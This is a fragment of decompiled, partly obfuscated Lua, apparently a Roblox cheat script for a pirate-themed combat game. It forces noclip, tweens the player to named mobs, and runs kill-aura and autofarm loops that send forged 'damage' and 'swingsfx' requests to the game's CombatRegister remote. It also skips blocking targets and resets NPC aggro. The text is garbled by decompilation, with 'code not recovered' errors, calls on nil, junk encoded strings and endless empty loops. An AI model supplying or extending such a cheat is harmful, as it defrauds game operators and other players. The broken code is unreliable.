								r35_3 = r35_3.Value == true
							end
							if magnitude < r14 then
								r14 = magnitude
								r15 = r3_1
							end
							if r32 then
								if r35_3 then
								else
									if magnitude < r13 then
										r13 = magnitude
										r16 = r3_1
									else
									end
								end
							else
								if magnitude < r13 then
									r13 = magnitude
									r16 = r3_1
								else
								end
							end
						else
						end
					else
					end
				else
				end
				while true do
					r2_1, r3_1 = stateF9(stateT9, stateC9)
					if r2_1 == nil then
						if r16 then
							return r16
						end
						return r15
					end
					stateC9 = r2_1
					if r3_1.Name == r30 then
						break
					else
						if r6 ~= "" then
							if string.find(r3_1.Name:lower(), r6, 1, true) then
								break
							else
								continue
							end
						else
							continue
						end
					end
				end
			end
		end
	end)("CoreGui")
	TweenToMob = (function(upv1, upv2, upv4, upv5, upv6, upv7, upv8, upv9, upv10, upv11, upv12, upv13, upv14, upv15, upv16, upv17, upv18, upv19, upv20, upv21, upv22)
		return function(r4)
			if upv1.Enabled then
				if upv2 >= 7725 then
					while true do
					end
				end
				return
			end
			if upv4() then
				return
			end
			if not (upv5) then return end
			if upv6 then
				local r6 = r4 or {}
				local r7 = r6.StopDistance or 3
				local r8 = r6.Raycast ~= false
				local r1_1 = r6.WalkOnWater ~= false
				upv7(false)
				upv8()
				upv9()
				upv10()
				upv1.Enabled = true
				upv1.IsMobTween = true
				upv1.ClimbStartTime = nil
				upv1.ClimbTpUsed = nil
				getgenv().NoclipOverride = true
				getgenv().OverrideType = "Noclip"
				local r10 = r6.MobName or "Fishman Karate User"
				local r11 = r6.Speed or 70
				local r13 = r6.Offset or Vector3.zero
				local r15 = r6.Container or workspace
				local r16 = upv5
				local r2_4 = upv6
				r2_4.PlatformStand = true
				r2_4.AutoRotate = false
				getgenv().WaterOverride = true
				if r1_1 then
					getgenv().WaterOverrideType = "Collide"
				else
					getgenv().WaterOverrideType = "NoCollide"
				end
				local bodyGyro = Instance.new("BodyGyro")
				bodyGyro.P = 200000
				bodyGyro.D = 1000
				bodyGyro.MaxTorque = Vector3.new(1e9, 1e9, 1e9)
				bodyGyro.Parent = r16
				local bodyVelocity = Instance.new("BodyVelocity")
				bodyVelocity.MaxForce = Vector3.new(1e9, 1e9, 1e9)
				bodyVelocity.Parent = r16
				upv1.Gyro = bodyGyro
				upv1.Vel = bodyVelocity
				local r23 = RaycastParams.new()
				r23.FilterDescendantsInstances = { upv11 }
				r23.FilterType = Enum.RaycastFilterType.Exclude
				local r24 = upv1
				local heartbeat = game:GetService("RunService").Heartbeat
				local r3 = heartbeat
				local connect = heartbeat.Connect
				local r4_1 = function()
					if upv1.Enabled then
						local character = upv12.Character
						local s6_1
						if character then
							s6_1 = character:FindFirstChild("Humanoid")
						else
							s6_1 = character
						end
						if character and s6_1 then
							if s6_1.Health <= 0 then
								upv9()
								return
							end
							if character ~= upv11 then
								upv9()
								return
							end
							if not upv1.Attached and upv4() then
								upv9()
								return
							end
							while getgenv().IsStunnedOverride do
							end
							;(nil )(table.unpack(nil, 1, (nil).n))
							return (nil >= nil)("gsub")
						end
						upv9()
						return
					end
					upv7(false)
				end
				r24.Conn = connect(r3, r4_1)
				return
			end
			return
		end
	end)(r69, r65, next, r133, r134, r51, "1", r70, r30, r23, r22, string.char, r100, r27, r84, r42, "TextColor3", r102, "image", r32, r48)
	TweenToMob2 = (function(upv1, upv2, upv3, upv4, upv5, upv6, upv7, upv8, upv9, upv11, upv12, upv13, upv14, upv15, upv16, upv17, upv18, upv19, upv20, upv21, upv22, upv23, upv24)
		return function(r5)
			if upv1.Enabled then
				return
			end
			if upv2() then
				return
			end
			if upv3 then
				if upv4 then
					local r8
					local function updateNoclipOverride()
						upv6(false)
						upv7()
						upv8()
						upv9()
						upv1.Enabled = true
						upv1.IsMobTween = true
						upv1.ClimbStartTime = nil
						upv1.ClimbTpUsed = nil
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
						getgenv().NoclipOverride = true
					end
					if r5 then
						r8 = r5
						if r8.StopDistance then
							if r8["/\8\5\4\3\t)\4\30\25\12\3\14\8"] then
								updateNoclipOverride()
							else
								updateNoclipOverride()
							end
						else
							updateNoclipOverride()
						end
					else
						r8 = {}
						if r8.StopDistance then
							updateNoclipOverride()
						elseif r8["/\8\5\4\3\t)\4\30\25\12\3\14\8"] then
							updateNoclipOverride()
						else
							updateNoclipOverride()
						end
					end
					error("code not recovered")
				end
				if upv5 then
					return
				end
				return
			end
			if upv5 then
				return
			end
		end
	end)(r69, next, r133, r134, r167, r51, "1", r70, r30, r23, r132, r22, string.char, r100, "TextColor3", "msg", r102, "Image", r83, "image", r32, r42, r48)
	r70_1 = function(...)
		r69.Attached = false
		r51(false)
		r69.Enabled = false
		r69.IsMobTween = false
		r69.ClimbStartTime = nil
		r69.ClimbTpUsed = nil
		r69.ClimbTopY = nil
		r69.ClimbRoseAt = nil
		r30()
		if r69.Conn then
			r69.Conn:Disconnect()
			r69.Conn = nil
		end
		if r69.Gyro then
			r69.Gyro:Destroy()
			r69.Gyro = nil
		end
		local Vel = r69.Vel;
		(nil )(nil)
		if Vel then
			return "Compass"
		end
		return nil
	end
	local combatRegister = r130_2:WaitForChild("Events"):WaitForChild("CombatRegister")
	local r108_2 = {}
	local r3_132 = { anim = "Punch1", index = 1 }
	r800001_7 = bit32.bxor(r800001_6, r1_5)
	r108_2[1] = r3_132
	r108_2[2] = { anim = "Punch2", index = 2 }
	r108_2[3] = { anim = "Punch3", index = 3 }
	r108_2[4] = { anim = "GroundPunch4", index = 4 }
	r800002_7 = r1_5
	r1_6 = r1_5 + r800001_7
	local r109_6 = {
		{ anim = "Slash1", index = 1 },
		{ anim = "Slash2", index = 2 },
		[3] = { anim = "Slash3", index = 3 },
		[4] = { anim = "GroundSlash4", index = 4 },
	}
	r2_210 = getgenv()
	if getgenv().NPCForceFieldNames then
		error("code not recovered")
	else
		r2_210.NPCForceFieldNames = {}
		r53_3, r54_3, r55_2 = ipairs({ "DungeonVillageGarrisonForceField", "ForceField" })
	end
	for r54_4, r55_3 in r53_3, r54_3, r55_2 do
		if table.find(getgenv().NPCForceFieldNames, r55_3) then
			continue
		end
		table.insert(getgenv().NPCForceFieldNames, r55_3)
	end
	setmetatable({}, { __mode = "k" })
	local r53_4 = (function(upv1)
		return function(r29)
			if r29 and r29.Parent then
				local r2 = upv1[r29]
				if r2 and tick() - r2["\210"] < 2 then
					return r2.v
				end
				local r2_1 = false
				pcall(function()
					for _, s4_1 in ipairs(getgenv().NPCForceFieldNames or {}) do
						if r29:FindFirstChild(s4_1, true) then
							r2_1 = true
							return
						end
					end
					r2_1 = r29:FindFirstChildOfClass("ForceField") ~= nil
				end)
				upv1[r29] = { t = tick(), v = r2_1 }
				return r2_1
			end
			return false
		end
	end)(r6)
	local r54_5 = (function(upv1, upv2, upv3)
		return function(r26)
			local r8 = {}
			local nPCs = workspace:FindFirstChild("NPCs")
			if nPCs and upv1 then
				for _, r4_2 in ipairs(nPCs:GetChildren()) do
					local r9_1 = r4_2.Name:lower()
					local r5_1 = getgenv().TweenToNPC
					r5_1 = r5_1 and getgenv().SelectedNPC and r4_2.Name == getgenv().SelectedNPC
					if ((not (getgenv().KillAura and not upv2(r4_2) or r5_1)) and not r9_1:find("\173\189\183\187\176\170")) and (not (r9_1:find("law") or r4_2.Name == "Donmingo Family" or r4_2.Name == "Fishman Karate User" or r4_2.Name == "Yeti" or r4_2.Name == "Crazy Wolf" or r4_2.Name == ";\4\11\30Q\5\25\20Q5\24\16\28\30\31\21\19\16\18\26" or r4_2.Name == "Roger" or r4_2.Name == "Hawk Eye")) then
						continue
					end
					local humanoidRootPart = r4_2:FindFirstChild("HumanoidRootPart")
					local humanoid = r4_2:FindFirstChildOfClass("Humanoid")
					if humanoidRootPart and humanoid and humanoid.Health > 0 and (humanoidRootPart.Position - upv1.Position).Magnitude <= r26 then
						table.insert(r8, humanoidRootPart)
					end
				end
			end
			if upv1 and #r8 > 1 then
				local position = upv1.Position
				local r5 = function(s34, s35)
					if upv3(896) >= 466 then
						return (s34.Position - position).Magnitude < (s35.Position - position).Magnitude
					end
					while true do
					end
				end
				table.sort(r8, r5)
				return r8
			end
			return r8
		end
	end)(r133, "l", r166)
	local r55_4 = function(...)
		local r11 = 15
		if getgenv().KillAura then
			r11 = math.max(tonumber(getgenv().KillAuraRange) or 15, 15)
		end
		local r2_2
		if getgenv().TweenToNPC then
			r2_2 = math.max((tonumber(getgenv().NPCOffsetY) or 9) + 6, r11)
		else
			r2_2 = r11
		end
		return r2_2
	end
	local r112_2 = function(...)
		if r72 then
			return r17[1]
		end
		for _, r3_1 in ipairs(r17) do
			local parent = r3_1.Parent
			if parent then
				if parent:FindFirstChild("Blocking") then
					continue
				end
				return r3_1
			end
			return r3_1
		end
		if getgenv().AttackBlockingMobs ~= false then
			return r17[1]
		end
		return nil
	end
	local r113_2 = function(...)
		r21 = r21 and r21.Name
		if getgenv().TweenToNPC then
			if r21 == nil then
				return nil
			end
			if r21 == getgenv().SelectedNPC then
				return "NPC"
			end
		end
		return nil
	end
	local r114_2 = function(r17)
		if r17 and r17.Parent then
			if r17:FindFirstChild("Blocking") then
				return true
			end
			if r17:FindFirstChild("Block") then
				return true
			end
			local r1, r2 = pcall(function()
				local s8 = r17:GetAttribute("Blocking")
				if s8 then
					return s8
				end
				return (r17:GetAttribute("\202\240\193\239\236\224\232\234\237\228"))
			end)
			if r1 and r2 == true then
				return true
			end
			local humanoid = r17:FindFirstChildOfClass("Humanoid")
			local r1_1
			if humanoid then
				r1_1 = humanoid:FindFirstChildOfClass("Animator")
			else
				r1_1 = humanoid
			end
			local r2_1 = false
			if r1_1 then
				pcall(function()
					for _, s4_1 in ipairs(r1_1:GetPlayingAnimationTracks()) do
						local animation = s4_1.Animation
						if not (animation) then continue end
						local s14 = string.find
						local s7 = string.lower
						local s6_1 = animation.Name
						s6_1 = s6_1 or ""
						if s14(s7(s6_1), "block", 1, true) then
							r2_1 = true
							return
						end
					end
				end)
				return r2_1
			end
			return r2_1
		end
		return false
	end
	setmetatable({}, { __mode = "k" })
	local r115_2 = function(...)
		if r19 then
			r19 = r19.Parent
			if r19 then
				local r1 = debug.getinfo(r19)
				if r1 then
					if getgenv()[r1 .. "FeintOnBlock"] ~= false then
						if loadstring(r19) then
							local r4_1 = r7[r19]
							if r4_1 then
								local r4_2 = tick() - r4_1
								return nil, "Humanoid"
							end
							pcall(function()
								r145:InvokeServer({ "swingsfx", r20, r21, "Ground", false, r22, 2, 1.5 })
							end)
							r7[r19] = tick()
							return true
						end
						r7[r19] = nil
						return false
					end
					return false
				end
			end
			return false
		end
		return false
	end
	getgenv().bossShuffleOffset = function(...)
		local genv = getgenv()
		if genv[r18 .. "Shuffle"] ~= true then
			return Vector3.zero
		end
		if r19 then
			if r19.Parent then
				local character = r22.Character
				if character then
					local child = character:FindFirstChild("HumanoidRootPart")
					if child then
						local r1 = Vector3.new(child.Position.X - r19.Position.X, 0, child.Position.Z - r19.Position.Z)
						local Magnitude = r1.Magnitude
						local r4, r1_1, r11, r13, r2_6, r2_7, r3, r7, r1_2, r2_8, r3_1
						local function computeResult5()
							r11.start = r13
							r11.target = r19
							r2_6 = -r19.CFrame.LookVector
							r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
							r3 = r2_7.Magnitude > 0.001
							if r3 then
								r7 = r2_7.Unit
								if not r7 then
									r7 = Vector3.new(0, 0, 1)
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return 3, r2_8 * r3_1 * r1_2
								end
							else
								r7 = Vector3.new(0, 0, 1)
							end
							r11.dir = r7
						end
						local function computeResult6()
							if r11.target ~= r19 then
								r11.start = r13
								r11.target = r19
								r2_6 = -r19.CFrame.LookVector
								r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
								r3 = r2_7.Magnitude > 0.001
								if r3 then
									r7 = r2_7.Unit
									if r7 then
										r11.dir = r7
										r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
										r2_8 = r11.dir
										r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
										return 3, r2_8 * r3_1 * r1_2
									end
									r7 = Vector3.new(0, 0, 1)
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return 3, r2_8 * r3_1 * r1_2
								end
								r7 = Vector3.new(0, 0, 1)
								r11.dir = r7
								r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
								r2_8 = r11.dir
								r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
								return 3, r2_8 * r3_1 * r1_2
							end
							if r1_1 * 2 <= r13 - r11.start then
								r11.start = r13
								r11.target = r19
								r2_6 = -r19.CFrame.LookVector
								r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
								r3 = r2_7.Magnitude > 0.001
								if r3 then
									r7 = r2_7.Unit
									if r7 then
										r11.dir = r7
										r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
										r2_8 = r11.dir
										r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
										return 3, r2_8 * r3_1 * r1_2
									end
									r7 = Vector3.new(0, 0, 1)
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return 3, r2_8 * r3_1 * r1_2
								end
								r7 = Vector3.new(0, 0, 1)
								r11.dir = r7
								r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
								r2_8 = r11.dir
								r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
								return 3, r2_8 * r3_1 * r1_2
							end
						end
						local function computeResult7()
							if r11.target ~= r19 then
								r11.start = r13
								r11.target = r19
								r2_6 = -r19.CFrame.LookVector
								r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
								r3 = r2_7.Magnitude > 0.001
								if r3 then
									r7 = r2_7.Unit
									if r7 then
										r11.dir = r7
										r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
										r2_8 = r11.dir
										r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
										return r2_8 * r3_1 * r1_2
									end
									r7 = Vector3.new(0, 0, 1)
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return r2_8 * r3_1 * r1_2
								end
								r7 = Vector3.new(0, 0, 1)
								r11.dir = r7
								r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
								r2_8 = r11.dir
								r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
								return r2_8 * r3_1 * r1_2
							end
							if r1_1 * 2 <= r13 - r11.start then
								r11.start = r13
								r11.target = r19
								r2_6 = -r19.CFrame.LookVector
								r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
								r3 = r2_7.Magnitude > 0.001
								if r3 then
									r7 = r2_7.Unit
									if r7 then
										r11.dir = r7
										r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
										r2_8 = r11.dir
										r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
										return r2_8 * r3_1 * r1_2
									end
									r7 = Vector3.new(0, 0, 1)
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return r2_8 * r3_1 * r1_2
								end
								r7 = Vector3.new(0, 0, 1)
								r11.dir = r7
								r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
								r2_8 = r11.dir
								r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
								return r2_8 * r3_1 * r1_2
							end
							r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
							r2_8 = r11.dir
							r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
							return r2_8 * r3_1 * r1_2
						end
						if not r1 then
							if not (Magnitude > 45) then
								r4 = math.max
								local r2_4 = tonumber(genv[r18 .. "ShufflePeriod"])
								if r2_4 then
									r1_1 = r4(r2_4, 0.05)
									r11 = r116[r18] or {}
									r116[r18] = r11
									r13 = tick()
									if r11.start then
										return computeResult7()
									end
									r11.start = r13
									r11.target = r19
									r2_6 = -r19.CFrame.LookVector
									r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
									r3 = r2_7.Magnitude > 0.001
									if r3 then
										r7 = r2_7.Unit
										if not r7 then
											r7 = Vector3.new(0, 0, 1)
											r11.dir = r7
											r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
											r2_8 = r11.dir
											r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
											return r2_8 * r3_1 * r1_2
										end
									else
										r7 = Vector3.new(0, 0, 1)
									end
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return r2_8 * r3_1 * r1_2
								end
								r2_4 = 0.4
								r1_1 = r4(r2_4, 0.05)
								r11 = r116[r18] or {}
								r116[r18] = r11
								r13 = tick()
								if r11.start then
									local exitBranch, v1 = computeResult6()
									if exitBranch == 3 then
										return v1
									end
								else
									local exitBranch, v1 = computeResult5()
									if exitBranch == 3 then
										return v1
									end
								end
								r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
								r2_8 = r11.dir
								r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
								return r2_8 * r3_1 * r1_2
							end
						else
							if not (Magnitude > 45) then
								r4 = math.max
								local r2_3 = tonumber(genv[r18 .. "ShufflePeriod"])
								if r2_3 then
									r1_1 = r4(r2_3, 0.05)
									r11 = r116[r18]
									r11 = r11 or {}
									r116[r18] = r11
									r13 = tick()
									if r11.start then
										return computeResult7()
									end
									r11.start = r13
									r11.target = r19
									r2_6 = -r19.CFrame.LookVector
									r2_7 = Vector3.new(r2_6.X, 0, r2_6.Z)
									r3 = r2_7.Magnitude > 0.001
									if r3 then
										r7 = r2_7.Unit
										if r7 then
											r11.dir = r7
											r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
											r2_8 = r11.dir
											r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
											return r2_8 * r3_1 * r1_2
										end
										r7 = Vector3.new(0, 0, 1)
										r11.dir = r7
										r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
										r2_8 = r11.dir
										r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
										return r2_8 * r3_1 * r1_2
									end
									r7 = Vector3.new(0, 0, 1)
									r11.dir = r7
									r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
									r2_8 = r11.dir
									r3_1 = tonumber(genv[r18 .. "ShuffleStuds"]) or 12
									return r2_8 * r3_1 * r1_2
								end
								r1_1 = r4(0.4, 0.05)
								r11 = r116[r18] or {}
								r116[r18] = r11
								r13 = tick()
								if r11.start then
									local exitBranch, v1 = computeResult6()
									if exitBranch == 3 then
										return v1
									end
								else
									local exitBranch, v1 = computeResult5()
									if exitBranch == 3 then
										return v1
									end
								end
								r1_2 = 0.5 - 0.5 * math.cos((r13 - r11.start) / r1_1 * 2 * 2 * 3.1415926535897931)
								return r11.dir * (tonumber(genv[r18 .. "ShuffleStuds"]) or 12) * r1_2
							end
						end
						return nil, "Enabled"
					end
				end
				return Vector3.zero
			end
			return Vector3.zero
		end
		return Vector3.zero
	end
	local r117_2 = function(...)
		if r4 and r4:IsA("Tool") then
			local r7_2 = r4:GetAttribute("MeleeTool")
			if r7_2 ~= nil then
				return r7_2 == true
			end
			local r7_4 = r4:GetAttribute("Category")
			if (r7_4 ~= nil) and (r7_4 ~= "Weapons") then
				return false
			end
			local r11 = r4.Name:lower()
			if r11:find("rod") then
				return false
			end
			if r11:find("pick") then
				return false
			end
			if r11:find("axe") then
				return false
			end
			local r7_5, r8 = pcall(function()
				return r130.Modules.SwordHandle.Swords:FindFirstChild(r4.Name) ~= nil
			end)
			if r7_5 and r8 then
				return false
			end
			return true
		end
		return false
	end
	local r118_2 = function(...)
		if r25 then
			for _, r3_1 in ipairs(r25:GetChildren()) do
				if spawn(r3_1) then
					return r3_1
				end
			end
			return nil
		end
		return nil
	end
	local r119_2 = (function(upv1)
		return function(r27)
			if r27 then
				local r1, r2 = pcall(function()
					return upv1.Modules.SwordHandle.Swords
				end)
				if r1 then
					if r2 then
						for _, r3_1 in ipairs(r2:GetChildren()) do
							if r27:FindFirstChild(r3_1.Name) then
								return r3_1.Name
							end
						end
						return nil
					end
					return nil
				end
				return nil
			end
			return nil
		end
	end)(r130)
	local r120_1 = function(...)
		local Backpack = r22:FindFirstChild("Backpack")
		if Backpack then
			for _, r6_1 in ipairs(Backpack:GetChildren()) do
				if spawn(r6_1) then
					return r3_1
				end
			end
			return nil
		end
		return nil
	end
	local r121_1 = function(...)
		local Backpack = r22:FindFirstChild("Backpack")
		local r3, r4 = pcall(function()
			return r130.Modules.SwordHandle.Swords
		end)
		if Backpack then
			if r3 then
				if r4 then
					for _, r4_2 in ipairs(Backpack:GetChildren()) do
						if r4_2:IsA("Tool") and r4:FindFirstChild(r4_2.Name) then
							return r4_2
						end
					end
					return nil
				end
				return nil
			end
			return nil
		end
		return nil
	end
	r800001_8 = bit32.bor(r800001_7, 2250371403)
	getgenv().WeaponCacheTTL = getgenv().WeaponCacheTTL or 0.2
	local r125_3 = function(...)
		local character = r22.Character
		if character then
			local r2 = os.clock()
			local function sharedStep2()
				r122 = character
				r123 = r2
				if r119(character) then
					r124 = "Sword"
				elseif r118(character) then
					r124 = "Melee"
				else
					r124 = nil
				end
			end
			if character ~= r122 then
				sharedStep2()
			else
				local r4 = r2 - r123
				local WeaponCacheTTL = getgenv().WeaponCacheTTL
				if WeaponCacheTTL then
					if WeaponCacheTTL < r4 then
						sharedStep2()
					end
				elseif r4 > 0.2 then
					sharedStep2()
				end
			end
			local r2_1 = r124
			if r124 then
				return r2_1
			end
			return r31
		end
		return r31
	end
	getgenv().InvalidateWeaponCache = function(...)
		r123 = 0
	end
	Char = function(...)
		local character = r22.Character
		if character then
			return character
		end
		return (r22.CharacterAdded:Wait())
	end
	if getgenv().HitDelay == false then
		getgenv().HitDelay = 0.4
	end
	local hitDelay = getgenv().HitDelay
	r800001_9 = bit32.bxor(r800001_8, 918346747)
	if hitDelay == r0 then
		getgenv().HitDelay = 0.4
	end
	r800001_10 = bit32.bxor(r800001_9, 918346747)
	task.spawn((function(upv2, upv3, upv4, upv5, upv6, upv7, upv8, upv9, upv10, upv11, upv12, upv13, upv14, upv15, upv16)
		return function(...)
			while task.wait() do
				if getgenv().autofarm or getgenv().haki or getgenv().KillAura or getgenv().TweenToNPC then
					if upv3(getgenv().WeaponType) == "Melee" then
						if not getgenv().autofarm and not getgenv().haki and (not (getgenv().KillAura or getgenv().TweenToNPC)) then
							continue
						end
						local r2_1 = Char()
						if not (upv4() or not upv5(r2_1)) then
							local r2_2 = upv6()
							if not (tick() - upv7 < r2_2 or not upv8) then
								local r4 = upv9(upv10())
								if #r4 ~= 0 then
									local r6 = upv11(r4)
									if r6 then
										if r6.Position and upv8.Position then
											local r20 = upv12[upv2]
											if r20 then
												if upv13(r6, "Melee", r20.index, upv14["\129\173\175\160\163\182\131\172\171\175\163\182\171\173\172\177"].Melee[r20.anim]) then
													upv7 = tick()
												else
													upv15:InvokeServer({
														"swingsfx",
														"Melee",
														r20.index,
														"Ground",
														false,
														upv14["\129\173\175\160\163\182\131\172\171\175\163\182\171\173\172\177"].Melee[r20.anim],
														2,
														1.5,
													})
													local r2_4 = r6.Position - upv8.Position
													if r2_4.Magnitude == 0 then
														r2_4 = upv8.CFrame.LookVector
													end
													local position = r6.Position
													upv15:InvokeServer({
														"damage",
														r4,
														"Melee",
														{ r20.index, "Ground", "Melee" },
														true,
														CFrame.new(r6.Position - r2_4.Unit * 5 + Vector3.new(0, 1, 0), position),
														aircombo = "Ground",
													})
													upv16(r4)
													upv7 = tick()
													upv2 += 1
													if upv2 > 4 then
														upv2 = 1
													end
												end
											else
												upv2 = 1
											end
										end
									else
										local r2_3 = getgenv()
										local attacksAllBlocking = getgenv().AttacksAllBlocking
										r2_3.AttacksAllBlocking = (attacksAllBlocking or 0) + 1
									end
								else
									upv2 = 1
								end
							end
						end
					end
				else
					upv2 = 1
				end
			end
		end
	end)(r110, r125, r39, r118, r41, r111, r133, "0", "9", rawget, string.gmatch, os.time, r130, r145, "O"))
	task.spawn((function(upv1, upv2, upv3, upv4, upv5, upv6, upv7, upv8, upv9, upv10, upv12, upv13, upv14, upv15)
		return function(...)
			local swords = upv1.Modules.SwordHandle.Swords
			while task.wait() do
				if getgenv().autofarm or getgenv().haki or getgenv().KillAura or getgenv().TweenToNPC then
					if upv3(getgenv().WeaponType) == "Sword" then
						if not getgenv().autofarm and not getgenv().haki and (not (getgenv().KillAura or getgenv().TweenToNPC)) then
							continue
						end
						local r8 = Char()
						if not upv4() then
							local r1_1, r2, r3 = pairs(swords:GetChildren())
							local r9 = nil
							for _, r3_1 in r1_1, r2, r3 do
								if r8:FindFirstChild(r3_1.Name) then
									r9 = r3_1.Name
									break
								end
								r9 = nil
							end
							if r9 then
								local r1_2 = upv5()
								if not (tick() - upv6 < r1_2 or not upv7) then
									local r12 = upv8(upv9())
									if #r12 ~= 0 then
										local r10 = upv10(r12)
										if r10 then
											if r10.Position and upv7.Position then
												local r20 = upv12[upv2]
												if r20 then
													local r7 = upv1.Modules.SwordHandle.Swords[r9]["\131\188\177\163\184\181\163"][r20.anim]
													if upv13(r10, "Sword", r20.index, r7) then
														upv6 = tick()
													else
														upv14:InvokeServer({
															"swingsfx",
															"Sword",
															r20.index,
															"Ground",
															false,
															r7,
															2,
															1.5,
														})
														if r10.Position and upv7.Position then
															local r1_4 = r10.Position - upv7.Position
															if r1_4.Magnitude == 0 then
																r1_4 = upv7.CFrame.LookVector
															end
															local r6 = r10.Position - r1_4.Unit * 5
															local r1_5 = CFrame.new
															local position = r10.Position
															upv14:InvokeServer({
																"damage",
																r12,
																"Sword",
																{ r20.index, "Ground", "Sword" },
																true,
																r1_5(r6 + Vector3.new(0, 1, 0), position),
																aircombo = "Ground",
															})
															upv15(r12)
															upv6 = tick()
															upv2 += 1
															if upv2 > 4 then
																upv2 = 1
															end
														end
													end
												else
													upv2 = 1
												end
											end
										else
											getgenv().AttacksAllBlocking = (getgenv().AttacksAllBlocking or 0) + 1
										end
									else
										upv2 = 1
									end
								end
							end
						end
					end
				else
					upv2 = 1
				end
			end
		end
	end)(r130, r110, r125, r39, r41, r111, r133, "0", "9", rawget, debug.traceback, os.time, r145, "O"))
	local r126_2 = function(...)
		local Backpack = r22:FindFirstChild("Backpack")
		if Backpack then
			for _, r4_1 in ipairs(Backpack:GetChildren()) do
				if r4_1:IsA("Tool") and (r4_1.Name:lower():find("rod")) then
					return true, r4_1
				end
			end
		end
		local r10_1 = r130:FindFirstChild("Stats" .. r22.Name)
		if r10_1 then
			local Inventory = r10_1.Inventory:WaitForChild("Inventory")
			if Inventory.Value and (Inventory.Value ~= "") then
				local r9_4, r10_3 = pcall(function()
					return r136:JSONDecode(Inventory.Value)
				end)
				if r9_4 then
					if type(r10_3) == "table" then
						for r10_5, r11_2 in pairs(r10_3) do
							if (0 < r11_2) and (r10_5:lower():find("rod")) then
								return true, nil, r10_5
							end
						end
					end
					return false
				end
				return false
			end
			return false
		end
		return false
	end
	local r3_135 = function(...)
		while task.wait(2) do
			local gen34 = __astra_forgen(ipairs(r143:GetChildren()))
			for _, _, r4 in gen34 do
				local loopExit = nil
				while true do
					local Humanoid, Aggro, r11
					if r4.Name == "Fishman Karate User" then
						Humanoid = r4:FindFirstChildOfClass("Humanoid")
						Aggro = r4:FindFirstChild("Aggro")
						if not Humanoid then
							loopExit = 1
							break
						end
						if not Aggro then
							loopExit = 1
							break
						end
						if not Aggro.Value then
							loopExit = 1
							break
						end
						r11 = Aggro:GetAttribute("LastAggro") or 0
						if not (tick() - r11 > 4) then
							loopExit = 1
							break
						end
						Aggro.Value = false
						local ok2, v2_2, v2_3 = gen34()
						if ok2 then
							r4 = v2_3
							continue
						end
						break
					end
					if r4.Name ~= "Yeti" then
						loopExit = 1
						break
					end
